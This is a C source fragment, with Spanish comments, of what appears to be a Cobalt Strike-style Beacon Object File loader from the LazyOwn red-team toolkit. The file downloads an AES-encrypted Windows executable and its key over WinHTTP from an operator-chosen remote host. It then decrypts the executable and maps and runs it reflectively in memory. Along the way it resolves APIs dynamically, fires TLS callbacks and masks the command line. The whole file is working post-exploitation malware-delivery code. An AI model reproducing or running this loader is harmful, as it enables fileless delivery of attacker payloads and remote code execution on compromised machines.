    for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
        DWORD vsize = SectionHeaderArr[i].Misc.VirtualSize;
        if (vsize == 0) vsize = SectionHeaderArr[i].SizeOfRawData;
        if (vsize == 0 || SectionHeaderArr[i].VirtualAddress >= imgSize) continue;
        if (vsize > imgSize - SectionHeaderArr[i].VirtualAddress)
            vsize = imgSize - SectionHeaderArr[i].VirtualAddress;
        DWORD oldProt = 0;
        DWORD prot = section_protection(SectionHeaderArr[i].Characteristics);
        pVirtualProtect_fn(pImageBase + SectionHeaderArr[i].VirtualAddress, vsize, prot, &oldProt);
    }
    if (ntHeader->OptionalHeader.SizeOfHeaders) {
        DWORD oldProt = 0;
        pVirtualProtect_fn(pImageBase, ntHeader->OptionalHeader.SizeOfHeaders, PAGE_READONLY, &oldProt);
    }

    // Registrar .pdata en la tabla de funciones de unwind
    IMAGE_DATA_DIRECTORY* excDir = GetPEDirectory(data, IMAGE_DIRECTORY_ENTRY_EXCEPTION);
    if (excDir && excDir->VirtualAddress && excDir->Size >= sizeof(IMAGE_RUNTIME_FUNCTION_ENTRY)) {
        typedef BOOLEAN (WINAPI *pRtlAddFunctionTable_t)(PVOID, DWORD, DWORD_PTR);
        pRtlAddFunctionTable_t pAddTable = (pRtlAddFunctionTable_t)pGetProcAddress(hKernel32, "RtlAddFunctionTable");
        if (!pAddTable && hNtdll)
            pAddTable = (pRtlAddFunctionTable_t)pGetProcAddress(hNtdll, "RtlAddFunctionTable");
        if (pAddTable) {
            DWORD count = excDir->Size / (DWORD)sizeof(IMAGE_RUNTIME_FUNCTION_ENTRY);
            pAddTable((PVOID)(pImageBase + excDir->VirtualAddress), count, (DWORD_PTR)pImageBase);
        }
    }

    // TLS callbacks antes del entry point
    IMAGE_DATA_DIRECTORY* tlsDir = GetPEDirectory(data, IMAGE_DIRECTORY_ENTRY_TLS);
    if (tlsDir && tlsDir->VirtualAddress && tlsDir->Size >= sizeof(IMAGE_TLS_DIRECTORY64)) {
        IMAGE_TLS_DIRECTORY64* tls = (IMAGE_TLS_DIRECTORY64*)(pImageBase + tlsDir->VirtualAddress);
        unsigned long long cbAddr = tls->AddressOfCallBacks;
        if (cbAddr) {
            void (**cbs)(PVOID, DWORD, PVOID) = (void (**)(PVOID, DWORD, PVOID))(ULONG_PTR)cbAddr;
            for (int i = 0; cbs[i] && i < 64; i++)
                cbs[i]((PVOID)pImageBase, DLL_PROCESS_ATTACH, NULL);
        }
    }

    build_thread_trampoline(pVirtualAlloc_fn, (unsigned long long)entryPoint, (unsigned long long)pImageBase);
    if (!g_thread_entry) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudo construir el trampolin del hilo\n");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Starting PE at %p (async)...\n", (void*)entryPoint);
    HANDLE hThread = pCreateThread_fn(NULL, 0, (LPTHREAD_START_ROUTINE)g_thread_entry, NULL, 0, NULL);
    if (hThread) {
        pCloseHandle_fn(hThread);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] CreateThread failed, running inline\n");
        ((void (*)(PVOID, DWORD, PVOID))entryPoint)((PVOID)pImageBase, DLL_PROCESS_ATTACH, NULL);
    }
}

// ================================
// DESCARGA
// ================================
DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD),
             BOOL (WINAPI *pVirtualFree_fn)(LPVOID, SIZE_T, DWORD)) {
    DATA data = {0};
    unsigned char* buffer = NULL;
    size_t buffer_capacity = 0;
    size_t buffer_size = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Iniciando descarga...\n");

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    if (!pLoadLibraryA || !pGetProcAddress) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: __imp_LoadLibraryA o __imp_GetProcAddress es NULL\n");
        return data;
    }

    HMODULE hWinHttp = pLoadLibraryA("winhttp.dll");
    if (!hWinHttp) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: LoadLibraryA('winhttp.dll') FAILED\n");
        return data;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: winhttp.dll cargado\n");

    // Resolver todas las funciones
    typedef HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpConnect)(HINTERNET, LPCWSTR, WORD, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpOpenRequest)(HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR*, DWORD);
    typedef BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR);
    typedef BOOL (WINAPI *pWinHttpReceiveResponse)(HINTERNET, LPVOID);
    typedef BOOL (WINAPI *pWinHttpQueryDataAvailable)(HINTERNET, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpReadData)(HINTERNET, LPVOID, DWORD, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpCloseHandle)(HINTERNET);
    typedef BOOL (WINAPI *pWinHttpQueryHeaders)(HINTERNET, DWORD, LPCWSTR, LPVOID, LPDWORD, LPDWORD);

    pWinHttpOpen pWinHttpOpen_fn = (pWinHttpOpen)pGetProcAddress(hWinHttp, "WinHttpOpen");
    pWinHttpConnect pWinHttpConnect_fn = (pWinHttpConnect)pGetProcAddress(hWinHttp, "WinHttpConnect");
    pWinHttpOpenRequest pWinHttpOpenRequest_fn = (pWinHttpOpenRequest)pGetProcAddress(hWinHttp, "WinHttpOpenRequest");
    pWinHttpSendRequest pWinHttpSendRequest_fn = (pWinHttpSendRequest)pGetProcAddress(hWinHttp, "WinHttpSendRequest");
    pWinHttpReceiveResponse pWinHttpReceiveResponse_fn = (pWinHttpReceiveResponse)pGetProcAddress(hWinHttp, "WinHttpReceiveResponse");
    pWinHttpQueryDataAvailable pWinHttpQueryDataAvailable_fn = (pWinHttpQueryDataAvailable)pGetProcAddress(hWinHttp, "WinHttpQueryDataAvailable");
    pWinHttpReadData pWinHttpReadData_fn = (pWinHttpReadData)pGetProcAddress(hWinHttp, "WinHttpReadData");
    pWinHttpCloseHandle pWinHttpCloseHandle_fn = (pWinHttpCloseHandle)pGetProcAddress(hWinHttp, "WinHttpCloseHandle");
    pWinHttpQueryHeaders pWinHttpQueryHeaders_fn = (pWinHttpQueryHeaders)pGetProcAddress(hWinHttp, "WinHttpQueryHeaders");

    if (!pWinHttpOpen_fn || !pWinHttpConnect_fn || !pWinHttpOpenRequest_fn || !pWinHttpSendRequest_fn ||
        !pWinHttpReceiveResponse_fn || !pWinHttpQueryDataAvailable_fn || !pWinHttpReadData_fn || !pWinHttpCloseHandle_fn || !pWinHttpQueryHeaders_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: No se pudieron resolver funciones de winhttp\n");
        goto cleanup_dll;
    }

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef int (WINAPI *pWideCharToMultiByte)(UINT, DWORD, LPCWSTR, int, LPSTR, int, LPCSTR, LPSTR*);
    pWideCharToMultiByte pWideCharToMultiByte_fn = NULL;
    if (hKernel32) {
        pWideCharToMultiByte_fn = (pWideCharToMultiByte)pGetProcAddress(hKernel32, "WideCharToMultiByte");
    }

    if (wresource && pWideCharToMultiByte_fn) {
        char resourceA[512] = {0};
        if (pWideCharToMultiByte_fn(CP_UTF8, 0, wresource, -1, resourceA, sizeof(resourceA)-1, NULL, NULL) > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Descargando: %s\n", resourceA);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "[*] Descargando recurso (conversión fallida)\n");
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] Descargando recurso (wresource nulo)\n");
    }

    // WinHttpOpen
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpOpen...\n");
    HINTERNET hSession = pWinHttpOpen_fn(L"LazyOwn-Downloader/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpOpen FAILED\n");
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpOpen OK\n");

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpConnect...\n");
    HINTERNET hConnect = pWinHttpConnect_fn(hSession, whost, (WORD)port, 0);
    if (!hConnect) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpConnect FAILED\n");
        pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpConnect OK\n");

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpOpenRequest...\n");
    HINTERNET hRequest = pWinHttpOpenRequest_fn(hConnect, L"GET", wresource, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hRequest) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpOpenRequest FAILED\n");
        pWinHttpCloseHandle_fn(hConnect);
        pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpOpenRequest OK\n");

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpSendRequest...\n");
    if (!pWinHttpSendRequest_fn(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpSendRequest FAILED\n");
        pWinHttpCloseHandle_fn(hRequest);
        pWinHttpCloseHandle_fn(hConnect);
        pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpSendRequest OK\n");

    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: Llamando a WinHttpReceiveResponse...\n");
    if (!pWinHttpReceiveResponse_fn(hRequest, NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpReceiveResponse FAILED\n");
        pWinHttpCloseHandle_fn(hRequest);
        pWinHttpCloseHandle_fn(hConnect);
        pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DEBUG] GetData: WinHttpReceiveResponse OK\n");

    DWORD dwStatus = 0;
    DWORD dwStatusSize = sizeof(DWORD);
    if (pWinHttpQueryHeaders_fn(hRequest, (DWORD)0x00000013 | (DWORD)0x20000000, NULL, &dwStatus, &dwStatusSize, NULL)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] HTTP status: %lu\n", dwStatus);
    }

    DWORD dwSize = 0;
    while (pWinHttpQueryDataAvailable_fn(hRequest, &dwSize) && dwSize > 0) {
        char* pszOutBuffer = (char*)pVirtualAlloc_fn(NULL, dwSize + 1, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pszOutBuffer) {
            BeaconPrintf(CALLBACK_ERROR, "[-] GetData: VirtualAlloc failed for buffer\n");
            break;
        }

        DWORD dwDownloaded = 0;
        if (!pWinHttpReadData_fn(hRequest, pszOutBuffer, dwSize, &dwDownloaded)) {
            BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpReadData failed\n");
            pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
            break;
        }

        if (buffer_size + dwDownloaded > buffer_capacity) {
            size_t new_capacity = (buffer_size + dwDownloaded) * 2;
            unsigned char* new_buffer = (unsigned char*)pVirtualAlloc_fn(NULL, new_capacity, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (!new_buffer) {
                BeaconPrintf(CALLBACK_ERROR, "[-] GetData: VirtualAlloc realloc failed\n");
                pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
                break;
            }
            if (buffer) {
                my_memcpy(new_buffer, buffer, buffer_size);
                pVirtualFree_fn(buffer, 0, MEM_RELEASE);
            }
            buffer = new_buffer;
            buffer_capacity = new_capacity;
        }

        my_memcpy(buffer + buffer_size, pszOutBuffer, dwDownloaded);
        buffer_size += dwDownloaded;
        pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
        dwSize = 0;
    }

    if (buffer_size == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: No data downloaded\n");
    } else {
        data.data = pVirtualAlloc_fn(NULL, buffer_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (data.data) {
            my_memcpy(data.data, buffer, buffer_size);
            data.len = buffer_size;
            BeaconPrintf(CALLBACK_OUTPUT, "[+] GetData: Descargado: %zu bytes\n", buffer_size);
        }
    }

    if (buffer) pVirtualFree_fn(buffer, 0, MEM_RELEASE);
    pWinHttpCloseHandle_fn(hRequest);
    pWinHttpCloseHandle_fn(hConnect);
    pWinHttpCloseHandle_fn(hSession);

cleanup_dll:
    // Liberar winhttp.dll
    if (hKernel32) {
        typedef BOOL (WINAPI *pFreeLibrary)(HMODULE);
        pFreeLibrary pFreeLibrary_fn = (pFreeLibrary)pGetProcAddress(hKernel32, "FreeLibrary");
        if (pFreeLibrary_fn) {
            pFreeLibrary_fn(hWinHttp);
        }
    }

    return data;
}

// ================================
// AES DECRYPT
// ================================
void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen) {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hAdvapi32 = pLoadLibraryA("advapi32.dll");
    if (!hAdvapi32) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudo cargar advapi32.dll\n");
        return;
    }

    typedef BOOL (WINAPI *pCryptAcquireContextW)(HCRYPTPROV*, LPCWSTR, LPCWSTR, DWORD, DWORD);
    typedef BOOL (WINAPI *pCryptCreateHash)(HCRYPTPROV, DWORD, HCRYPTKEY, DWORD, HCRYPTHASH*);
    typedef BOOL (WINAPI *pCryptHashData)(HCRYPTHASH, BYTE*, DWORD, DWORD);
    typedef BOOL (WINAPI *pCryptDeriveKey)(HCRYPTPROV, DWORD, HCRYPTHASH, DWORD, HCRYPTKEY*);
    typedef BOOL (WINAPI *pCryptDecrypt)(HCRYPTKEY, HCRYPTHASH, BOOL, DWORD, BYTE*, DWORD*);
    typedef BOOL (WINAPI *pCryptDestroyKey)(HCRYPTKEY);
    typedef BOOL (WINAPI *pCryptDestroyHash)(HCRYPTHASH);
    typedef BOOL (WINAPI *pCryptReleaseContext)(HCRYPTPROV, DWORD);

    pCryptAcquireContextW pCryptAcquireContextW_fn = (pCryptAcquireContextW)pGetProcAddress(hAdvapi32, "CryptAcquireContextW");
    pCryptCreateHash pCryptCreateHash_fn = (pCryptCreateHash)pGetProcAddress(hAdvapi32, "CryptCreateHash");
    pCryptHashData pCryptHashData_fn = (pCryptHashData)pGetProcAddress(hAdvapi32, "CryptHashData");
    pCryptDeriveKey pCryptDeriveKey_fn = (pCryptDeriveKey)pGetProcAddress(hAdvapi32, "CryptDeriveKey");
    pCryptDecrypt pCryptDecrypt_fn = (pCryptDecrypt)pGetProcAddress(hAdvapi32, "CryptDecrypt");
    pCryptDestroyKey pCryptDestroyKey_fn = (pCryptDestroyKey)pGetProcAddress(hAdvapi32, "CryptDestroyKey");
    pCryptDestroyHash pCryptDestroyHash_fn = (pCryptDestroyHash)pGetProcAddress(hAdvapi32, "CryptDestroyHash");
    pCryptReleaseContext pCryptReleaseContext_fn = (pCryptReleaseContext)pGetProcAddress(hAdvapi32, "CryptReleaseContext");

    if (!pCryptAcquireContextW_fn || !pCryptCreateHash_fn || !pCryptHashData_fn || !pCryptDeriveKey_fn ||
        !pCryptDecrypt_fn || !pCryptDestroyKey_fn || !pCryptDestroyHash_fn || !pCryptReleaseContext_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudieron resolver funciones de advapi32\n");
        return;
    }

    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    HCRYPTKEY hKey = 0;

    if (!pCryptAcquireContextW_fn(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptAcquireContextW failed\n");
        return;
    }
    if (!pCryptCreateHash_fn(hProv, CALG_SHA_256, 0, 0, &hHash)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptCreateHash failed\n");
        goto cleanup;
    }
    if (!pCryptHashData_fn(hHash, (BYTE*)key, keyLen, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptHashData failed\n");
        goto cleanup;
    }
    if (!pCryptDeriveKey_fn(hProv, CALG_AES_256, hHash, 0, &hKey)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptDeriveKey failed\n");
        goto cleanup;
    }
    if (!pCryptDecrypt_fn(hKey, 0, FALSE, 0, (BYTE*)shellcode, &shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptDecrypt failed\n");
        goto cleanup;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Decryption successful\n");

cleanup:
    if (hKey) pCryptDestroyKey_fn(hKey);
    if (hHash) pCryptDestroyHash_fn(hHash);
    if (hProv) pCryptReleaseContext_fn(hProv, 0);
}

// ================================
// FUNCIÓN PRINCIPAL BOF
// ================================
void go(char *args, int alen) {
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Iniciando loader BOF Args=%.*s\n", alen, args);

    char host[64]   = {0};
    int  port       = 0;
    char pe[64]     = {0};
    char keyfile[64]= {0};

    ParseArgs(args, alen, host, &port, pe, keyfile);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Parsed: %s:%d/%s/%s\n", host, port, pe, keyfile);
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudo cargar kernel32.dll\n");
        return;
    }


    typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pMultiByteToWideChar pMultiByteToWideChar_fn = (pMultiByteToWideChar)pGetProcAddress(hKernel32, "MultiByteToWideChar");
    pVirtualAlloc_t pVirtualAlloc_fn = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree_fn = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    if (!pMultiByteToWideChar_fn || !pVirtualAlloc_fn || !pVirtualFree_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudieron resolver funciones de kernel32\n");
        return;
    }

    wchar_t* whost = NULL;
    wchar_t* wpe = NULL;
    wchar_t* wkey = NULL;
    DATA PE = {0};
    DATA keyData = {0};

    // Convertir host
    int len = pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    whost = (wchar_t*)pVirtualAlloc_fn(NULL, (size_t)len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!whost) goto cleanup;
    if (pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, whost, len) == 0) goto cleanup;

    // Convertir pe
    len = pMultiByteToWideChar_fn(CP_UTF8, 0, pe, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wpe = (wchar_t*)pVirtualAlloc_fn(NULL, (size_t)len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wpe) goto cleanup;
    if (pMultiByteToWideChar_fn(CP_UTF8, 0, pe, -1, wpe, len) == 0) goto cleanup;

    // Convertir keyfile
    len = pMultiByteToWideChar_fn(CP_UTF8, 0, keyfile, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wkey = (wchar_t*)pVirtualAlloc_fn(NULL, (size_t)len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wkey) goto cleanup;
    if (pMultiByteToWideChar_fn(CP_UTF8, 0, keyfile, -1, wkey, len) == 0) goto cleanup;

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Descargando PE cifrado de %s:%d/%s\n", host, port, pe);
    PE = GetData(whost, port, wpe, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!PE.data || PE.len == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Error al descargar el PE cifrado\n");
        goto cleanup;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Descargando clave de %s:%d/%s\n", host, port, keyfile);
    keyData = GetData(whost, port, wkey, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!keyData.data || keyData.len == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Error al descargar la clave\n");
        goto cleanup;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] PE: %p (%zu bytes) | Clave: %p (%zu bytes)\n", PE.data, PE.len, keyData.data, keyData.len);
    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Desencriptando PE...\n");

    DecryptAES((char*)PE.data, (DWORD)PE.len, (char*)keyData.data, (DWORD)keyData.len);

    sz_masqCmd_Ansi = "whatEver";
    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Cargando y ejecutando PE...\n");
    PELoader((char*)PE.data, (DWORD)PE.len);

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Finalizado\n");

cleanup:
    if (whost) pVirtualFree_fn(whost, 0, MEM_RELEASE);
    if (wpe) pVirtualFree_fn(wpe, 0, MEM_RELEASE);
    if (wkey) pVirtualFree_fn(wkey, 0, MEM_RELEASE);
    if (PE.data) pVirtualFree_fn(PE.data, 0, MEM_RELEASE);
    if (keyData.data) pVirtualFree_fn(keyData.data, 0, MEM_RELEASE);
}
